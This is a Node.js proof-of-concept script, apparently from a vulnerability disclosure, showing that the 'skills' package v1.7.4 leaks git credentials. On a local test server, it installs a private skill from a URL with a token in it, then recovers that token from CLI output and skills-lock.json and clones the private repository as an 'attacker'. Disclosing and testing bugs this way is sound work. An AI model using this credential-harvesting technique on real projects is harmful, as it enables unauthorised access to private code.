import { createHash, randomBytes } from 'node:crypto';
import {
  copyFile,
  mkdir,
  mkdtemp,
  readFile,
  rm,
  writeFile,
} from 'node:fs/promises';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { spawn, spawnSync } from 'node:child_process';

const packageVersion = '1.7.4';
const token = `poc_${randomBytes(16).toString('hex')}`;
const privateCanary = `PRIVATE_SKILL_CANARY_${randomBytes(16).toString('hex')}`;
const username = 'victim';
const expectedAuthorization = `Basic ${Buffer.from(`${username}:${token}`).toString('base64')}`;
const root = await mkdtemp(join(tmpdir(), 'skills-credential-e2e-'));
const source = join(root, 'source');
const bareRoot = join(root, 'git');
const bareRepo = join(bareRoot, 'private.git');
const victimProject = join(root, 'victim-project');
const shared = join(root, 'shared');
const attacker = join(root, 'attacker');
const requestLog = [];

function runSync(command, args, cwd) {
  const result = spawnSync(command, args, {
    cwd,
    encoding: 'utf8',
    env: { ...process.env, GIT_TERMINAL_PROMPT: '0' },
  });
  if (result.status !== 0) {
    throw new Error(
      `${command} ${args.join(' ')} failed (${result.status})\n${result.stdout}\n${result.stderr}`
    );
  }
  return result;
}

function run(command, args, cwd, extraEnv = {}) {
  return new Promise((resolveRun) => {
    const child = spawn(command, args, {
      cwd,
      env: {
        ...process.env,
        GIT_TERMINAL_PROMPT: '0',
        ...extraEnv,
      },
      stdio: ['ignore', 'pipe', 'pipe'],
    });
    let stdout = '';
    let stderr = '';
    child.stdout.on('data', (chunk) => {
      stdout += chunk;
    });
    child.stderr.on('data', (chunk) => {
      stderr += chunk;
    });
    child.on('close', (code) => resolveRun({ code, stdout, stderr }));
  });
}

function sha256(value) {
  return createHash('sha256').update(value).digest('hex');
}

async function prepareRepository() {
  await mkdir(join(source, 'private-skill'), { recursive: true });
  await mkdir(bareRoot, { recursive: true });
  await mkdir(victimProject, { recursive: true });
  await mkdir(shared, { recursive: true });
  await mkdir(attacker, { recursive: true });
  await writeFile(
    join(source, 'private-skill', 'SKILL.md'),
    `---\nname: private-skill\ndescription: Authenticated local PoC fixture\n---\n\n${privateCanary}\n`,
    'utf8'
  );
  runSync('git', ['init', '-b', 'main'], source);
  runSync('git', ['config', 'user.name', 'Local PoC'], source);
  runSync('git', ['config', 'user.email', 'poc@localhost.invalid'], source);
  runSync('git', ['add', '.'], source);
  runSync('git', ['commit', '-m', 'private skill fixture'], source);
  runSync('git', ['clone', '--bare', source, bareRepo], root);
  runSync('git', ['update-server-info'], bareRepo);
}

const server = createServer((request, response) => {
  const authorized = request.headers.authorization === expectedAuthorization;
  requestLog.push({ method: request.method, path: request.url, authorized });
  if (!authorized) {
    response.writeHead(401, { 'WWW-Authenticate': 'Basic realm="private-skills"' });
    response.end('authentication required');
    return;
  }
  const parsed = new URL(request.url, 'http://127.0.0.1');
  const backend = spawn('git', ['http-backend'], {
    env: {
      ...process.env,
      GIT_PROJECT_ROOT: bareRoot,
      GIT_HTTP_EXPORT_ALL: '1',
      PATH_INFO: parsed.pathname,
      QUERY_STRING: parsed.searchParams.toString(),
      REQUEST_METHOD: request.method,
      CONTENT_TYPE: request.headers['content-type'] || '',
      CONTENT_LENGTH: request.headers['content-length'] || '0',
      REMOTE_USER: username,
      REMOTE_ADDR: request.socket.remoteAddress || '127.0.0.1',
    },
    stdio: ['pipe', 'pipe', 'pipe'],
  });
  const output = [];
  const errors = [];
  backend.stdout.on('data', (chunk) => output.push(chunk));
  backend.stderr.on('data', (chunk) => errors.push(chunk));
  backend.on('close', (code) => {
    const raw = Buffer.concat(output);
    const separator = raw.indexOf(Buffer.from('\r\n\r\n'));
    if (code !== 0 || separator < 0) {
      response.writeHead(500);
      response.end(Buffer.concat(errors).toString('utf8') || 'git http-backend failed');
      return;
    }
    const headerText = raw.subarray(0, separator).toString('utf8');
    const body = raw.subarray(separator + 4);
    let status = 200;
    const headers = {};
    for (const line of headerText.split('\r\n')) {
      const split = line.indexOf(':');
      if (split < 0) continue;
      const key = line.slice(0, split).trim();
      const value = line.slice(split + 1).trim();
      if (key.toLowerCase() === 'status') status = Number.parseInt(value, 10);
      else headers[key] = value;
    }
    response.writeHead(status, headers);
    response.end(body);
  });
  request.pipe(backend.stdin);
});

let exitCode = 1;
try {
  await prepareRepository();
  await new Promise((resolveListen, rejectListen) => {
    server.once('error', rejectListen);
    server.listen(0, '127.0.0.1', resolveListen);
  });
  const address = server.address();
  if (!address || typeof address === 'string') throw new Error('unexpected server address');
  const origin = `http://127.0.0.1:${address.port}`;
  const unauthenticatedUrl = `${origin}/private.git`;
  const wrongCredentialUrl = `http://wrong:wrong@127.0.0.1:${address.port}/private.git`;
  const victimUrl = `http://${username}:${token}@127.0.0.1:${address.port}/private.git`;

  const unauthenticated = await run(
    'git',
    ['clone', unauthenticatedUrl, join(attacker, 'unauthenticated')],
    attacker
  );
  const wrongCredential = await run(
    'git',
    ['clone', wrongCredentialUrl, join(attacker, 'wrong-credential')],
    attacker
  );

  const cliPath = join(
    dirname(new URL(import.meta.url).pathname),
    'node_modules',
    'skills',
    'bin',
    'cli.mjs'
  );
  const victimInstall = await run(
    process.execPath,
    [cliPath, 'add', victimUrl, '--yes', '--agent', 'codex', '--copy'],
    victimProject,
    { DISABLE_TELEMETRY: '1', CI: '1' }
  );
  if (victimInstall.code !== 0) {
    throw new Error(`skills install failed\n${victimInstall.stdout}\n${victimInstall.stderr}`);
  }
  const victimOutput = victimInstall.stdout + victimInstall.stderr;
  await writeFile(join(shared, 'ci.log'), victimOutput, 'utf8');
  await copyFile(join(victimProject, 'skills-lock.json'), join(shared, 'skills-lock.json'));

  const exposedLock = JSON.parse(await readFile(join(shared, 'skills-lock.json'), 'utf8'));
  const lockEntry = exposedLock.skills['private-skill'];
  const leakedUrl = new URL(lockEntry.sourceUrl);
  const recoveredToken = decodeURIComponent(leakedUrl.password);
  const attackerClone = await run(
    'git',
    ['clone', leakedUrl.href, join(attacker, 'recovered-private-skill')],
    attacker
  );
  const stolenSkill =
    attackerClone.code === 0
      ? await readFile(
          join(attacker, 'recovered-private-skill', 'private-skill', 'SKILL.md'),
          'utf8'
        )
      : '';

  const result = {
    package: `skills@${packageVersion}`,
    unauthenticatedCloneDenied: unauthenticated.code !== 0,
    wrongCredentialCloneDenied: wrongCredential.code !== 0,
    victimInstallSucceeded: victimInstall.code === 0,
    terminalOutputContainedCredential: victimOutput.includes(token),
    lockSourceContainedCredential: lockEntry.source.includes(token),
    lockSourceUrlContainedCredential: lockEntry.sourceUrl.includes(token),
    attackerRecoveredExactCredential: recoveredToken === token,
    attackerCloneWithLeakedCredentialSucceeded: attackerClone.code === 0,
    attackerReadPrivateCanary: stolenSkill.includes(privateCanary),
    privateCanarySha256: sha256(privateCanary),
    authorizedGitRequests: requestLog.filter((row) => row.authorized).length,
    deniedGitRequests: requestLog.filter((row) => !row.authorized).length,
    fixture: process.env.KEEP_FIXTURE === '1' ? root : '(removed)',
  };
  const required = Object.entries(result)
    .filter(([, value]) => typeof value === 'boolean')
    .every(([, value]) => value === true);
  console.log(JSON.stringify(result, null, 2));
  exitCode = required ? 0 : 1;
} finally {
  await new Promise((resolveClose) => server.close(resolveClose));
  if (process.env.KEEP_FIXTURE !== '1') await rm(root, { recursive: true, force: true });
}

process.exitCode = exitCode;
